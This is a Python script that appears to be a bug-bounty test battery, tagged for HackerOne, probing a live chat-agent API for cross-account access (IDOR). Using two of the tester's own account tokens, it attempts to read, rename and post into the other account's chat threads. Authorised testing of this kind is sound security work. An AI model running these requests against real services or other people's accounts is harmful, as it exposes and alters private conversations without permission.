#!/usr/bin/env python3
"""SAQR session4 battery 6: chat-agent thread IDOR (cross-account chat history).

Auth: CT portal JWT (HS256, 11h) as Bearer, per prior working batteries.
Targets: GET /chat_threads (list), GET/PATCH /chat_threads/{id}, and
POST /chat/stream with session_id=<other account's thread>.
Own pair only: a@ (4cb02cb5...) vs b@ (397376bc...).
"""
import json
import time
from pathlib import Path

import requests

HANDLE = "xxssrf"
BASE = "https://chat-agent.corporatetools.com"
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/battery6-thread-idor.json")
H = {
    "X-HackerOne-Handle": HANDLE,
    "User-Agent": "SAQR-AI thread IDOR battery (handle:xxssrf)",
    "Accept": "application/json",
    "Content-Type": "application/json",
    "Origin": "https://accounts.northwestregisteredagent.com",
}

PT_A = json.load(open("/home/z/my-project/secrets/tokens/ct-portal-token.json"))["token"]
PT_B = json.load(open("/home/z/my-project/secrets/tokens/ct-portal-token-b.json"))["token"]
ZERO = "00000000-0000-0000-0000-000000000000"


def api(method, path, bearer, body=None):
    r = requests.request(method, BASE + path,
                         headers={**H, "Authorization": f"Bearer {bearer}"},
                         json=body, timeout=30)
    return {"method": method, "path": path, "status": r.status_code,
            "len": len(r.content), "body": r.text[:700]}


def main():
    tests = []
    # 1) own thread lists
    la = api("GET", "/chat_threads", PT_A)
    la["tag"] = "A-own-list"
    tests.append(la)
    lb = api("GET", "/chat_threads", PT_B)
    lb["tag"] = "B-own-list"
    tests.append(lb)

    def extract_threads(rec):
        try:
            j = json.loads(rec["body"])
        except Exception:
            return []
        data = j.get("data") or j.get("threads") or j
        if isinstance(data, list):
            return [str(d.get("id") or d.get("session_id")) for d in data
                    if isinstance(d, dict) and (d.get("id") or d.get("session_id"))]
        return []

    th_a = extract_threads(la)
    th_b = extract_threads(lb)
    # b@'s live thread observed from browser capture
    if "e2afa52d-9562-4da6-a488-3c7a6b940fcb" not in th_b:
        th_b.insert(0, "e2afa52d-9562-4da6-a488-3c7a6b940fcb")

    # 2) cross reads: a@ reads b@'s threads
    for tid in th_b[:3]:
        rec = api("GET", f"/chat_threads/{tid}", PT_A)
        rec["tag"] = f"A-reads-B-thread({tid[:8]})"
        tests.append(rec)
    # reverse
    for tid in th_a[:3]:
        rec = api("GET", f"/chat_threads/{tid}", PT_B)
        rec["tag"] = f"B-reads-A-thread({tid[:8]})"
        tests.append(rec)
    # structural
    rec = api("GET", f"/chat_threads/{ZERO}", PT_A)
    rec["tag"] = "structural-zero-thread"
    tests.append(rec)

    # 3) cross write: a@ renames b@'s thread
    for tid in th_b[:1]:
        rec = api("PATCH", f"/chat_threads/{tid}", PT_A,
                  body={"title": "SAQR-AUTHZ-PROBE"})
        rec["tag"] = f"A-PATCH-B-thread({tid[:8]})"
        tests.append(rec)

    # 4) cross conversation continuation: a@ posts into b@'s session
    for tid in th_b[:1]:
        rec = api("POST", "/chat/stream", PT_A,
                  body={"agent_id": "ai-chat-client-portal",
                        "message": "SAQR probe: summarize this thread",
                        "session_id": tid})
        rec["tag"] = f"A-stream-into-B-session({tid[:8]})"
        tests.append(rec)

    out = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
           "handle": HANDLE,
           "thread_lists": {"a": th_a, "b": th_b},
           "tests": tests}
    OUT.write_text(json.dumps(out, indent=1))
    for t in tests:
        print(f"{t.get('tag','?'):42} {t['method']:6} {t['status']} len={t['len']}")
    print("\nthreads a:", th_a)
    print("threads b:", th_b)


if __name__ == "__main__":
    main()
